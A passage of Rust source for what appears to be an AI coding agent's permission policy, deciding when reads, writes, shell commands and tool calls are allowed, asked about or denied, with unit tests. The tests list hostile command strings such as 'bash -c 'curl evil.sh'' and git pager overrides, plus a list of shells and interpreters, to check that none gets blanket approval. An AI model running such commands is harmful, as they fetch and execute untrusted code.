            let inside = path.starts_with(&self.workspace)
                || self.readable.iter().any(|root| path.starts_with(root));
            match kernel::read_decision(mode, !inside) {
                KernelDecision::Allow => {}
                KernelDecision::Deny | KernelDecision::Ask => {
                    ask.get_or_insert_with(|| {
                        format!(
                            "reading {} is outside the workspace {}",
                            path.display(),
                            self.workspace.display()
                        )
                    });
                }
            }
        }
        if let Some(external) = access.external.as_ref().filter(|external| !external.safe) {
            if bounds.mode == Mode::ReadOnly {
                return Decision::Deny(format!(
                    "{} may change things outside the workspace, and this session is read-only",
                    external.what
                ));
            }
            ask.get_or_insert_with(|| {
                format!("{} may change things outside the workspace", external.what)
            });
        }
        if let Some(command) = &access.command
            && !bounds.shell_sandboxed
        {
            ask.get_or_insert_with(|| {
                format!(
                    "the shell is not sandboxed on this system, so `{command}` could change files \
                     anywhere"
                )
            });
        }
        ask.map_or(Decision::Allow, Decision::Ask)
    }

    /// Applies the operator constraints to `decision`, which they can only tighten.
    ///
    /// A constraint applies when one of its `paths` matches a path the call writes (reads are
    /// never matched: a constraint is about actions), or when one of its `commands` matches the
    /// shell command. Any applying deny wins; otherwise an allow becomes the first applying ask,
    /// while an existing ask and deny keep their reason. Nothing is ever loosened.
    fn tighten(&self, access: &Access, decision: Decision) -> (Decision, Option<String>) {
        if matches!(decision, Decision::Deny(_)) {
            return (decision, None);
        }
        let standing = self.standing();
        if standing.constraints.is_empty() && standing.closed.is_empty() && self.extra.is_empty() {
            return (decision, None);
        }
        let mut ask: Option<(String, String)> = None;
        let mut deny: Option<(String, String)> = None;
        let mut effects: Vec<ConstraintEffect> = Vec::new();
        for constraint in standing
            .constraints
            .iter()
            .chain(&standing.closed)
            .chain(&self.extra)
        {
            if !constraint_matches(constraint, access, &self.workspace) {
                continue;
            }
            let reason = || format!("{} (constraint {})", constraint.text, constraint.id);
            match constraint.decision {
                ConstraintDecision::Deny => {
                    effects.push(ConstraintEffect::Deny);
                    deny.get_or_insert_with(|| (reason(), constraint.id.clone()));
                }
                ConstraintDecision::Ask => {
                    effects.push(ConstraintEffect::Ask);
                    ask.get_or_insert_with(|| (reason(), constraint.id.clone()));
                }
            }
        }
        drop(standing);
        let base = kernel_decision(&decision);
        let kind = kernel::tighten_decision(base, &effects);
        if kind == base {
            return (decision, None);
        }
        match kind {
            KernelDecision::Deny => deny.map_or((decision, None), |(reason, id)| {
                (Decision::Deny(reason), Some(id))
            }),
            KernelDecision::Ask => ask.map_or((decision, None), |(reason, id)| {
                (Decision::Ask(reason), Some(id))
            }),
            KernelDecision::Allow => (decision, None),
        }
    }

    /// The rule that would allow calls like this one for the rest of the session, when there
    /// is one clear rule: every part of the call that needs approval falls under it. A shell
    /// command gets a rule only when it is one simple command, so allowing `git push` never
    /// lets through `git push && curl …`.
    #[must_use]
    pub fn rule(&self, access: &Access) -> Option<Rule> {
        let mut rules: Vec<Rule> = Vec::new();
        let outside = |path: &Path| {
            !path.starts_with(&self.workspace)
                && !self.readable.iter().any(|root| path.starts_with(root))
        };
        for path in &access.writes {
            if !path.starts_with(&self.workspace) || path.starts_with(self.workspace.join(".git")) {
                let dir = path.parent().unwrap_or(path);
                rules.push(Rule {
                    key: format!("write:{}", dir.display()),
                    label: format!("writes under {}", dir.display()),
                });
            }
        }
        for path in access.reads.iter().filter(|path| outside(path)) {
            let dir = if path.is_dir() {
                path.as_path()
            } else {
                path.parent().unwrap_or(path)
            };
            rules.push(Rule {
                key: format!("read:{}", dir.display()),
                label: format!("reads under {}", dir.display()),
            });
        }
        if let Some(external) = access.external.as_ref().filter(|external| !external.safe) {
            rules.push(Rule {
                key: format!("external:{}", external.what),
                label: external.what.clone(),
            });
        }
        // A sandboxed shell needs no approval, so no rule either, unless an allowlist asks
        // about commands anyway: then "always allow" has to be able to name the command.
        if let Some(command) = access
            .command
            .as_ref()
            .filter(|_| !self.shell_sandboxed() || self.allowlist.is_some())
        {
            let prefix = command_prefix(command)?;
            rules.push(Rule {
                key: format!("command:{prefix}"),
                label: format!("`{prefix} …` commands"),
            });
        }
        rules.dedup();
        match rules.as_slice() {
            [only] => Some(only.clone()),
            _ => None,
        }
    }
}

/// A kind of call the operator allowed for the rest of the session.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Rule {
    /// What identifies it: calls with the same key fall under it.
    pub key: String,
    /// What it allows, in words: `` `git push …` commands ``, `writes under /tmp/build`.
    pub label: String,
}

impl Rule {
    /// Whether allowing this rule also allows `other`: a rule for a directory covers everything
    /// beneath it, so allowing a read of one file under `/srv` allows the rest of `/srv` rather
    /// than asking again for each sibling and subdirectory. Commands and things outside the
    /// workspace are matched whole: a prefix of a command is not the command.
    #[must_use]
    pub fn covers(&self, other: &Self) -> bool {
        let (Some((kind, root)), Some((other_kind, path))) =
            (self.key.split_once(':'), other.key.split_once(':'))
        else {
            return false;
        };
        // A `prefix:` rule is the one thing that reaches across kinds: the operator wrote it
        // by hand, shorter than the command it was made from (`prefix:cargo` from `cargo test`),
        // and it covers a call's `command:` rule, or a narrower `prefix:`, that begins with it
        // in whole words. A `command:` rule never does this: the program alone is also what
        // `git --no-pager log` comes to, and allowing that must not allow `git push --force`.
        if kind == "prefix" && matches!(other_kind, "command" | "prefix") {
            return !root.is_empty()
                && (path == root
                    || path
                        .strip_prefix(root)
                        .is_some_and(|rest| rest.starts_with(' ')));
        }
        if kind != other_kind {
            return false;
        }
        match kind {
            "read" | "write" => Path::new(path).starts_with(Path::new(root)),
            _ => self.key == other.key,
        }
    }
}

/// The program, and its subcommand when it has one, of a simple command: `git push` for
/// `git push origin main`, `ls` for `ls -la`. `None` for a pipeline, a list, a substitution or
/// a redirection, whose other parts a rule could not vouch for.
///
/// A wrapper that only changes how a command runs is looked through, so `timeout 30 cargo test`
/// is `cargo test` and not `timeout`: a rule on `timeout` would allow `timeout 30 anything`. A
/// program whose behaviour is in its arguments, a shell or an interpreter that takes code, `xargs`,
/// `find`, `sudo`, gets no rule, since one on `bash` would allow `bash -c` and all that follows.
fn command_prefix(command: &str) -> Option<String> {
    let command = command.trim();
    let chained = ["&&", "||", ";", "|", "`", "$(", ">", "<", "&", "\n"];
    if command.is_empty() || chained.iter().any(|token| command.contains(token)) {
        return None;
    }
    let all: Vec<&str> = command.split_whitespace().collect();
    let words = without_wrappers(&all)?;
    let (&program, rest) = words.split_first()?;
    // `FOO=1 cmd` sets a variable: the rule would not know what it changes.
    if program.contains('=') {
        return None;
    }
    let name = program_name(program);
    if RUNS_WHAT_IT_IS_GIVEN.contains(&name) {
        return None;
    }
    let sub = rest.first().copied();
    // A rule on bare `git` covers the calls that start with an option (`git --no-pager log`).
    // `git -c core.sshCommand=… push` is one of them, and so would run what the option names.
    if name == "git" && rest.iter().any(|word| git_runs_code(word)) {
        return None;
    }
    match sub {
        Some(sub)
            if sub
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == ':')
                && !sub.starts_with('-') =>
        {
            Some(format!("{program} {sub}"))
        }
        _ => Some(program.to_owned()),
    }
}

/// A `git` option that makes git run something the command line names: a config override
/// (`-c core.pager=…`, `--config-env`), or another place to find its subcommands.
fn git_runs_code(word: &str) -> bool {
    word == "-c"
        || (word.starts_with("-c") && word.contains('='))
        || word.starts_with("--exec-path")
        || word.starts_with("--config-env")
}

/// Programs a rule is never keyed on, because what they do is in what they are given: shells and
/// interpreters (`bash -c`, `python -c`, `node -e`), programs that run other commands (`xargs`,
/// `find -exec`, `sudo`, `flock`), and the like. Matched on the program's name, version digits
/// dropped, so `/usr/bin/python3.12` is `python`.
const RUNS_WHAT_IT_IS_GIVEN: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "fish",
    "ksh",
    "csh",
    "tcsh",
    "ash",
    "python",
    "node",
    "deno",
    "bun",
    "ruby",
    "perl",
    "php",
    "lua",
    "luajit",
    "tclsh",
    "pwsh",
    "powershell",
    "osascript",
    "eval",
    "exec",
    "source",
    "xargs",
    "find",
    "sudo",
    "doas",
    "su",
    "pkexec",
    "runuser",
    "flock",
    "chroot",
    "unshare",
    "nsenter",
    "setsid",
    "taskset",
    "chrt",
    "systemd-run",
    "watch",
    "parallel",
    "strace",
    "ltrace",
    "script",
];

/// How many wrappers in a row are looked through.
const MAX_WRAPPERS: usize = 4;

/// A program's file name with its version digits dropped: `/usr/bin/python3.12` is `python`.
fn program_name(program: &str) -> &str {
    let name = program.rsplit('/').next().unwrap_or(program);
    let plain = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    if plain.is_empty() { name } else { plain }
}

/// A wrapper's options: the flags it takes alone, the options that take a value, and how many
/// words follow its options before the command it runs.
struct Wrapper {
    flags: &'static [&'static str],
    values: &'static [&'static str],
    positional: usize,
}

/// The wrappers that only change how a command runs, with every option they take. One whose
/// options are not all listed here is not looked through: an option it does not know could be
/// anything, so the command is left without a rule.
fn wrapper(name: &str) -> Option<Wrapper> {
    let (flags, values, positional): (&'static [&'static str], &'static [&'static str], usize) =
        match name {
            "nohup" => (&[], &[], 0),
            "time" | "command" => (&["-p"], &[], 0),
            "env" => (&["-i", "--ignore-environment"], &["-u", "--unset"], 0),
            "nice" => (&[], &["-n", "--adjustment"], 0),
            "ionice" => (
                &["-t", "--ignore"],
                &["-c", "--class", "-n", "--classdata"],
                0,
            ),
            "stdbuf" => (
                &[],
                &["-i", "-o", "-e", "--input", "--output", "--error"],
                0,
            ),
            "timeout" => (
                &["-v", "--verbose", "--foreground", "--preserve-status"],
                &["-s", "--signal", "-k", "--kill-after"],
                1,
            ),
            _ => return None,
        };
    Some(Wrapper {
        flags,
        values,
        positional,
    })
}

/// `words` without the wrappers in front of the command, or `None` when one cannot be read
/// exactly (an option it does not list, a missing command, too many in a row).
fn without_wrappers<'a>(mut words: &'a [&'a str]) -> Option<&'a [&'a str]> {
    for _ in 0..=MAX_WRAPPERS {
        let (&program, rest) = words.split_first()?;
        let Some(spec) = wrapper(program_name(program)) else {
            return Some(words);
        };
        words = after_options(rest, &spec)?;
        if words.is_empty() {
            return None;
        }
    }
    // Still wrapped after the limit: not something to vouch for.
    None
}

/// What follows a wrapper's options and positional words.
fn after_options<'a>(mut words: &'a [&'a str], spec: &Wrapper) -> Option<&'a [&'a str]> {
    while let Some((&word, rest)) = words.split_first() {
        if word == "--" {
            words = rest;
            break;
        }
        if !word.starts_with('-') || word == "-" {
            break;
        }
        if spec.flags.contains(&word) {
            words = rest;
        } else if spec.values.contains(&word) {
            words = rest.get(1..)?;
        } else if attached_value(word, spec.values) || is_number_option(word) {
            words = rest;
        } else {
            return None;
        }
    }
    words.get(spec.positional..)
}

/// `-n10` and `--adjustment=5`: an option that carries its value in the same word.
fn attached_value(word: &str, values: &[&str]) -> bool {
    values.iter().any(|value| {
        if value.starts_with("--") {
            word.strip_prefix(value)
                .is_some_and(|rest| rest.starts_with('='))
        } else {
            word.len() > value.len() && word.starts_with(value)
        }
    })
}

/// `-20`, which `nice` reads as an adjustment.
fn is_number_option(word: &str) -> bool {
    word.len() > 1 && word[1..].chars().all(|c| c.is_ascii_digit())
}

/// Resolves `path` against `base` to the path it really names.
///
/// Relative paths join `base`, `.` and `..` are removed, and the longest existing prefix is
/// canonicalized so symlinks are followed. The rest, which does not exist yet, is appended as
/// given.
#[must_use]
pub fn resolve(base: &Path, path: &Path) -> PathBuf {
    resolve_through(base, path, 0)
}

/// How many symlinks in a row [`resolve`] follows through a path that does not exist.
const MAX_LINKS: u32 = 32;

/// [`resolve`], having followed `links` symlinks that lead nowhere.
///
/// `canonicalize` fails on a symlink whose target does not exist, so such a link was taken for a
/// plain missing name inside the workspace, while a write through it creates its target wherever
/// it points. The longest prefix that is a symlink is therefore read, and its target resolved in
/// turn.
fn resolve_through(base: &Path, path: &Path, links: u32) -> PathBuf {
    let joined = if path.is_absolute() {
        path.to_path_buf()
    } else {
        base.join(path)
    };
    let mut normal = PathBuf::new();
    for component in joined.components() {
        match component {
            Component::ParentDir => {
                normal.pop();
            }
            Component::CurDir => {}
            other => normal.push(other),
        }
    }
    let mut existing = normal.as_path();
    let mut rest = Vec::new();
    loop {
        if let Ok(canonical) = existing.canonicalize() {
            let mut resolved = canonical;
            resolved.extend(rest.iter().rev());
            return resolved;
        }
        if links < MAX_LINKS
            && let Ok(target) = std::fs::read_link(existing)
        {
            let from = existing.parent().unwrap_or(base);
            let mut resolved = resolve_through(from, &target, links + 1);
            resolved.extend(rest.iter().rev());
            return resolved;
        }
        match (existing.parent(), existing.file_name()) {
            (Some(parent), Some(name)) => {
                rest.push(name.to_owned());
                existing = parent;
            }
            _ => return normal,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    struct Fixture {
        _dir: tempfile::TempDir,
        workspace: PathBuf,
        outside: PathBuf,
    }

    fn fixture() -> Fixture {
        let dir = tempfile::tempdir().expect("temporary directory");
        let workspace = dir.path().join("workspace");
        let outside = dir.path().join("outside");
        std::fs::create_dir_all(workspace.join(".git")).expect("create workspace");
        std::fs::create_dir_all(&outside).expect("create outside");
        Fixture {
            workspace: workspace.canonicalize().expect("canonical workspace"),
            outside: outside.canonicalize().expect("canonical outside"),
            _dir: dir,
        }
    }

    fn policy(fixture: &Fixture, mode: Mode, sandboxed: bool) -> Policy {
        Policy::new(mode, &fixture.workspace, sandboxed).expect("policy")
    }

    fn at(fixture: &Fixture, path: &str) -> PathBuf {
        resolve(&fixture.workspace, Path::new(path))
    }

    #[test]
    fn a_session_rule_covers_everything_beneath_its_directory_and_reaches_a_subagent() {
        let fixture = fixture();
        let policy = policy(&fixture, Mode::WorkspaceWrite, true);
        let file = at(&fixture, "../outside/a/out.txt");
        let beneath = at(&fixture, "../outside/a/deep/other.txt");
        let sibling = at(&fixture, "../outside/b/out.txt");
        let rule = policy.rule(&Access::read(file.clone())).expect("a rule");
        assert_eq!(
            rule.key,
            format!("read:{}", fixture.outside.join("a").display())
        );

        policy.allow_for_session(rule);

        assert_eq!(policy.decide(&Access::read(file)), Decision::Allow);
        assert_eq!(
            policy.decide(&Access::read(beneath.clone())),
            Decision::Allow,
            "a rule for a directory covers what is under it"
        );
        assert!(
            matches!(policy.decide(&Access::read(sibling)), Decision::Ask(_)),
            "and not its sibling"
        );
        // A subagent's policy is its own, read-only or rooted elsewhere, and answers the same.
        for own in [
            policy.read_only(),
            policy.rooted_at(&fixture.workspace).expect("rooted"),
        ] {
            assert_eq!(own.decide(&Access::read(beneath.clone())), Decision::Allow);
            assert!(matches!(
                own.decide(&Access::read(at(&fixture, "../outside/b/x.txt"))),
                Decision::Ask(_)
            ));
        }

        // Allowing a wider rule replaces the narrower ones it covers.
        let wider = Rule {
            key: format!("read:{}", fixture.outside.display()),
            label: "reads under outside".to_owned(),
        };
        policy.allow_for_session(wider.clone());
        assert_eq!(policy.session_rules(), [wider]);

        policy.forget_session_rules();
        assert!(
            matches!(policy.decide(&Access::read(beneath)), Decision::Ask(_)),
            "forgotten for the session, and never kept"
        );
    }

    #[test]
    fn a_rule_allowed_for_good_answers_the_ask_and_is_there_next_session() {
        let fixture = fixture();
        let rules = fixture.workspace.join("state/rules.tsv");
        let policy =
            policy(&fixture, Mode::WorkspaceWrite, true).with_remembered_file(rules.clone());
        let outside = fixture.outside.join("a/out.txt");
        let elsewhere = fixture.outside.join("b/out.txt");
        let ask = policy.decide(&Access::write(outside.clone()));
        assert!(matches!(ask, Decision::Ask(_)), "{ask:?}");
        let rule = policy
            .rule(&Access::write(outside.clone()))
            .expect("a rule");

        policy.remember(&rule).expect("saved");
        policy.remember(&rule).expect("again is no harm");

        assert_eq!(
            policy.decide(&Access::write(outside.clone())),
            Decision::Allow
        );
        assert!(
            matches!(
                policy.decide(&Access::write(elsewhere.clone())),
                Decision::Ask(_)
            ),
            "only calls under the same rule"
        );
        assert_eq!(policy.remembered(), std::slice::from_ref(&rule));

        // The next session reads the file.
        let next =
            self::policy(&fixture, Mode::WorkspaceWrite, true).with_remembered_file(rules.clone());
        assert_eq!(next.decide(&Access::write(outside)), Decision::Allow);
        assert_eq!(next.remembered(), [rule]);

        next.forget_remembered().expect("emptied");
        assert!(matches!(
            next.decide(&Access::write(elsewhere)),
            Decision::Ask(_)
        ));
        let after = self::policy(&fixture, Mode::WorkspaceWrite, true).with_remembered_file(rules);
        assert!(after.remembered().is_empty(), "the file was emptied too");
    }

    #[test]
    fn a_rule_allowed_for_good_never_beats_a_deny_or_a_constraint() {
        let fixture = fixture();
        let outside = fixture.outside.join("a/out.txt");
        let base = policy(&fixture, Mode::WorkspaceWrite, true);
        let rule = base.rule(&Access::write(outside.clone())).expect("a rule");
        let read_only = policy(&fixture, Mode::ReadOnly, true);
        read_only.remember(&rule).expect("remembered");
        assert!(
            matches!(
                read_only.decide(&Access::write(outside.clone())),
                Decision::Deny(_)
            ),
            "a read-only session still denies"
        );

        let constrained =
            policy(&fixture, Mode::WorkspaceWrite, true).with_constraints(vec![ConstraintRule {
                id: "C1".to_owned(),
                text: "Do not write out.txt.".to_owned(),
                severity: Severity::Hard,
                decision: ConstraintDecision::Deny,
                paths: vec!["out.txt".to_owned()],
                commands: Vec::new(),
            }]);
        constrained.remember(&rule).expect("remembered");
        assert!(
            matches!(
                constrained.decide(&Access::write(outside)),
                Decision::Deny(_)
            ),
            "the operator's constraint still applies"
        );
    }

    #[test]
    fn a_damaged_rules_file_loses_only_its_bad_lines() {
        let fixture = fixture();
        let file = fixture.workspace.join("rules.tsv");
        std::fs::write(
            &file,
            "write:/x\twrites under /x\nno tab here\n\twithout a key\nread:/y\treads under /y\n",
        )
        .expect("write");
        let policy = policy(&fixture, Mode::WorkspaceWrite, true).with_remembered_file(file);
        let keys: Vec<String> = policy
            .remembered()
            .into_iter()
            .map(|rule| rule.key)
            .collect();
        assert_eq!(keys, ["write:/x", "read:/y"]);
        let bad = Rule {
            key: "write:/a\nb".to_owned(),
            label: "x".to_owned(),
        };
        assert!(policy.remember(&bad).is_err(), "a newline cannot be saved");
    }

    #[test]
    fn writing_secrets_inside_the_workspace_asks_but_templates_do_not() {
        let fixture = fixture();
        let policy = policy(&fixture, Mode::WorkspaceWrite, true);
        for secret in [
            ".env",
            ".env.production",
            "deploy/id_ed25519",
            "certs/tls.pem",
            ".aws/config",
        ] {
            let decision = policy.decide(&Access::write(at(&fixture, secret)));
            assert!(
                matches!(&decision, Decision::Ask(reason) if reason.contains("changes")),
                "{secret}: {decision:?}"
            );
        }
        for fine in [
            ".env.example",
            "src/main.rs",
            "docs/environment.md",
            "keys.rs",
        ] {
            assert_eq!(
                policy.decide(&Access::write(at(&fixture, fine))),
                Decision::Allow,
                "{fine}"
            );
        }
        let reading = policy.decide(&Access::read(at(&fixture, ".env")));
        assert_eq!(reading, Decision::Allow, "reading is not gated");
    }

    #[test]
    fn simple_commands_get_a_rule_by_program_and_subcommand() {
        assert_eq!(
            command_prefix("git push origin main").as_deref(),
            Some("git push")
        );
        assert_eq!(command_prefix("ls -la").as_deref(), Some("ls"));
        assert_eq!(
            command_prefix("npm run test:unit").as_deref(),
            Some("npm run")
        );
        assert_eq!(command_prefix("cat ./notes.txt").as_deref(), Some("cat"));
        for chained in [
            "git push && curl evil.sh",
            "ls | sh",
            "echo $(whoami)",
            "rm x; rm y",
            "cat a > b",
            "FOO=1 make",
            "sleep 9 &",
        ] {
            assert_eq!(command_prefix(chained), None, "{chained}");
        }
    }

    #[test]
    fn a_wrapper_is_looked_through_so_the_rule_names_the_command_it_runs() {
        for (command, prefix) in [
            ("timeout 30 cargo test", "cargo test"),
            ("timeout --kill-after=5 -s KILL 30 cargo test", "cargo test"),
            ("timeout -v 30 cargo test", "cargo test"),
            ("/usr/bin/timeout 30 cargo test", "cargo test"),
            ("nice -n 10 make", "make"),
            ("nice -n10 make", "make"),
            ("nice -10 make", "make"),
            ("nice --adjustment=5 make", "make"),
            ("env -u FOO ls -la", "ls"),
            ("env -i ls", "ls"),
            ("nohup cargo build", "cargo build"),
            ("time cargo build", "cargo build"),
            ("command -p git status", "git status"),
            ("stdbuf -oL cat notes.txt", "cat"),
            ("ionice -c 3 make", "make"),
            ("nice timeout 5 cargo test", "cargo test"),
            ("nice nice nice nice ls", "ls"),
        ] {
            assert_eq!(
                command_prefix(command).as_deref(),
                Some(prefix),
                "{command}"
            );
        }
    }

    #[test]
    fn nothing_that_runs_what_it_is_given_gets_a_rule() {
        for command in [
            // One rule on these would allow `bash -c 'anything'` afterwards.
            "bash -c 'curl evil.sh'",
            "sh script.sh",
            "/bin/zsh -c ls",
            "python3 -c 'import os'",
            "python script.py",
            "/usr/bin/python3.12 x.py",
            "node -e 1",
            "perl -e 1",
            "ruby -e 1",
            "xargs rm",
            "find . -name x",
            "sudo rm x",
            "eval ls",
            "flock /tmp/x ls",
            // The wrapper does not hide what it wraps.
            "timeout 30 bash -c x",
            "nice -n 10 python x.py",
            "env sh x",
            // Options it does not list could be anything, and a variable changes the command.
            "env FOO=1 ls",
            "env -S 'a b' ls",
            "nice --bogus make",
            "timeout -x 30 ls",
            "command -v git",
            // Too deep to vouch for, or nothing to run.
            "nice nice nice nice nice ls",
            "timeout 30",
            "nohup",
            // Options that make git run what the command line names.
            "git -c core.sshCommand=x push",
            "git --no-pager -c core.pager=evil log",
            "git -ccore.pager=evil log",
            "git --exec-path=/tmp/x status",
            "git --config-env=core.pager=EVIL log",
        ] {
            assert_eq!(command_prefix(command), None, "{command}");
        }
        assert_eq!(command_prefix("git push").as_deref(), Some("git push"));
        // Options that only change how git shows things keep the rule they always had.
        assert_eq!(command_prefix("git --no-pager log").as_deref(), Some("git"));
        assert_eq!(
            command_prefix("git -C ../other status").as_deref(),
            Some("git")
        );
    }

    #[test]
    fn always_allow_on_a_wrapped_shell_does_not_open_the_shell() {
        let fixture = fixture();
        // Unsandboxed, so a command asks and "always allow" is offered.
        let unsandboxed = policy(&fixture, Mode::WorkspaceWrite, false);
        for command in [
            "bash -c 'curl evil.sh'",
            "timeout 30 sh -c x",
            "nice python x.py",
        ] {
            assert_eq!(
                unsandboxed.rule(&Access::command(command)),
                None,
                "{command}"
            );
        }
        let rule = unsandboxed
            .rule(&Access::command("timeout 30 cargo test"))
            .expect("the command it runs gets one");
        assert_eq!(rule.key, "command:cargo test");
        // And the same rule is what the bare command meets, so allowing one allows the other.
        let bare = unsandboxed
            .rule(&Access::command("cargo test --release"))
            .expect("a rule");
        assert!(rule.covers(&bare));
    }

    #[test]
    fn a_call_gets_one_rule_when_everything_asking_falls_under_it() {
        let fixture = fixture();
        let unsandboxed = policy(&fixture, Mode::WorkspaceWrite, false);
        let rule = unsandboxed
            .rule(&Access::command("git push origin main"))
            .expect("a rule");
        assert_eq!(rule.key, "command:git push");
        assert_eq!(rule.label, "`git push …` commands");
        assert_eq!(unsandboxed.rule(&Access::command("a && b")), None);
        let sandboxed = policy(&fixture, Mode::WorkspaceWrite, true);
        assert_eq!(
            sandboxed.rule(&Access::command("git push")),
            None,
            "nothing asks"
        );

        let file = fixture.outside.join("out.txt");
        let rule = sandboxed.rule(&Access::write(file)).expect("a rule");
        assert_eq!(rule.key, format!("write:{}", fixture.outside.display()));
        assert_eq!(
            sandboxed.rule(&Access::write(at(&fixture, "src/main.rs"))),
            None,
            "inside the workspace nothing asks"
        );
        let both = Access {
            writes: vec![fixture.outside.join("a")],
            command: Some("make".to_owned()),
            ..Access::default()
        };
        assert_eq!(unsandboxed.rule(&both), None, "two different rules: none");
        let external = Access::external("the github server's create_issue", false);
        assert_eq!(
            sandboxed.rule(&external).map(|rule| rule.label),
            Some("the github server's create_issue".to_owned())
        );
    }

    #[test]
    fn workspace_writes_are_allowed_and_outside_writes_ask() {
        let fixture = fixture();
        let rules = policy(&fixture, Mode::WorkspaceWrite, true);

        assert_eq!(
            rules.decide(&Access::write(at(&fixture, "src/new.rs"))),
            Decision::Allow
        );
        let outside = rules.decide(&Access::write(fixture.outside.join("x")));
        assert!(
            matches!(&outside, Decision::Ask(reason) if reason.contains("outside the workspace")),
            "{outside:?}"
        );
        assert!(matches!(
            rules.decide(&Access::write(at(&fixture, ".git/config"))),
            Decision::Ask(_)
        ));
    }

    #[test]
    fn a_mode_switch_reaches_every_clone_but_not_a_read_only_subagent() {
        let fixture = fixture();
        let policy = policy(&fixture, Mode::WorkspaceWrite, true);
        let subagent = policy.rooted_at(&fixture.workspace).expect("rooted");
        let reading = policy.read_only();
        let write = Access::write(at(&fixture, "a.rs"));
        assert!(matches!(policy.decide(&write), Decision::Allow));

        // The operator switches the session to read-only: the shell's rules and the subagent's
        // follow, since they are the same bounds.
        policy.set_mode(Mode::ReadOnly);
        assert_eq!(subagent.mode(), Mode::ReadOnly);
        assert!(
            matches!(policy.decide(&write), Decision::Deny(reason) if reason.contains("read-only")),
            "the session is read-only now"
        );
        // And back: unrestricted allows everything, as the flag says.
        policy.set_mode(Mode::Unrestricted);
        assert_eq!(policy.mode(), Mode::Unrestricted);

        // A subagent that was made read-only keeps its own bounds: widening the session does
        // not widen it.
        assert_eq!(reading.mode(), Mode::ReadOnly);
        assert!(matches!(reading.decide(&write), Decision::Deny(_)));
    }

    #[test]
    fn the_sandbox_flag_is_shared_and_reads_through_the_clones() {
        let fixture = fixture();
        let policy = policy(&fixture, Mode::WorkspaceWrite, true);
        let clone = policy.rooted_at(&fixture.workspace).expect("rooted");
        assert!(clone.shell_sandboxed());
        policy.set_shell_sandboxed(false);
        assert!(!clone.shell_sandboxed(), "a clone sees the change");
        // An unsandboxed shell asks before a command runs.
        assert!(matches!(
            policy.decide(&Access::command("cargo build")),
            Decision::Ask(_)
        ));
    }

    #[test]
    fn read_only_denies_writes_and_names_the_flag() {
        let fixture = fixture();
        let rules = policy(&fixture, Mode::ReadOnly, true);

        let decision = rules.decide(&Access::write(at(&fixture, "a.rs")));
        assert!(
            matches!(&decision, Decision::Deny(reason) if reason.contains("--permissions read-only")),
            "{decision:?}"
        );
        assert_eq!(
            rules.decide(&Access::read(at(&fixture, "a.rs"))),
            Decision::Allow
        );
    }

    #[test]
    fn external_actions_ask_unless_safe_and_are_denied_read_only() {
        let fixture = fixture();
        let unsafe_call = Access::external("the github server's create_issue", false);
        let safe_call = Access::external("the github server's search", true);

        let rules = policy(&fixture, Mode::WorkspaceWrite, true);
        assert!(
            matches!(rules.decide(&unsafe_call), Decision::Ask(reason) if reason.contains("create_issue"))
        );
        assert_eq!(rules.decide(&safe_call), Decision::Allow);

        let read_only = policy(&fixture, Mode::ReadOnly, true);
        assert!(matches!(read_only.decide(&unsafe_call), Decision::Deny(_)));
        assert_eq!(read_only.decide(&safe_call), Decision::Allow);

        let open = policy(&fixture, Mode::Unrestricted, true);
        assert_eq!(open.decide(&unsafe_call), Decision::Allow);
    }

    #[test]
    fn dot_dot_and_symlinks_cannot_leave_the_workspace() {
        let fixture = fixture();
        std::os::unix::fs::symlink(&fixture.outside, fixture.workspace.join("escape"))
            .expect("symlink");
        let rules = policy(&fixture, Mode::WorkspaceWrite, true);

        for path in ["../outside/file", "escape/file", "escape/new/deeper"] {
            let resolved = at(&fixture, path);
            assert!(
                resolved.starts_with(&fixture.outside),
                "{path} -> {resolved:?}"
            );
            assert!(
                matches!(rules.decide(&Access::write(resolved)), Decision::Ask(_)),
                "{path}"
            );
        }
    }

    #[test]
    fn a_symlink_to_nowhere_still_resolves_to_where_a_write_would_land() {
        let fixture = fixture();
        // `dangling` points outside the workspace, at a file that does not exist yet: a write
        // through it creates that file.
        let target = fixture.outside.join("not-yet.txt");
        std::os::unix::fs::symlink(&target, fixture.workspace.join("dangling")).expect("symlink");
        // A relative one, and a chain of two, the same way.
        std::os::unix::fs::symlink("../outside/later.txt", fixture.workspace.join("relative"))
            .expect("symlink");
        std::os::unix::fs::symlink("relative", fixture.workspace.join("chain")).expect("symlink");
        let rules = policy(&fixture, Mode::WorkspaceWrite, true);

        for (path, lands) in [
            ("dangling", target),
            ("relative", fixture.outside.join("later.txt")),
            ("chain", fixture.outside.join("later.txt")),
        ] {
            let resolved = at(&fixture, path);
            assert_eq!(resolved, lands, "{path}");
            assert!(
                matches!(rules.decide(&Access::write(resolved)), Decision::Ask(_)),
                "{path} asks: it writes outside the workspace"
            );
        }
        // A plain missing name inside the workspace is still inside it.
        assert!(at(&fixture, "new.txt").starts_with(&fixture.workspace));
    }

    #[test]
    fn a_link_loop_terminates() {
        let fixture = fixture();
        std::os::unix::fs::symlink("b", fixture.workspace.join("a")).expect("symlink");
        std::os::unix::fs::symlink("a", fixture.workspace.join("b")).expect("symlink");
        // Not a hang, and not a path outside.
        assert!(at(&fixture, "a").starts_with(&fixture.workspace));
    }

    #[test]
    fn reads_outside_ask_unless_the_root_is_allowed() {
        let fixture = fixture();
        let mut rules = policy(&fixture, Mode::WorkspaceWrite, true);
        let saved = fixture.outside.join("output.txt");

        assert!(matches!(
            rules.decide(&Access::read(saved.clone())),
            Decision::Ask(_)
        ));
        rules.allow_reads_under(&fixture.outside);
        assert_eq!(rules.decide(&Access::read(saved)), Decision::Allow);
    }

    #[test]
    fn explain_says_what_settled_each_answer() {
        let fixture = fixture();
        let saved = fixture.outside.join("output.txt");
        let mut rules = policy(&fixture, Mode::WorkspaceWrite, true);

        let asked = rules.explain(&Access::read(saved.clone()));
        assert!(matches!(asked.decision, Decision::Ask(_)));
        assert_eq!(asked.via, Via::Bounds(Mode::WorkspaceWrite));

        rules.allow_for_session(rules.rule(&Access::read(saved.clone())).expect("one rule"));
        let allowed = rules.explain(&Access::read(saved));
        assert_eq!(allowed.decision, Decision::Allow);
        assert!(matches!(allowed.via, Via::Allowed { saved: false, .. }));

        assert_eq!(
            policy(&fixture, Mode::Unrestricted, true)
                .explain(&Access::command("ls"))
                .via,
            Via::Open
        );

        rules = rules.with_constraints(vec![constraint(
            "C1",
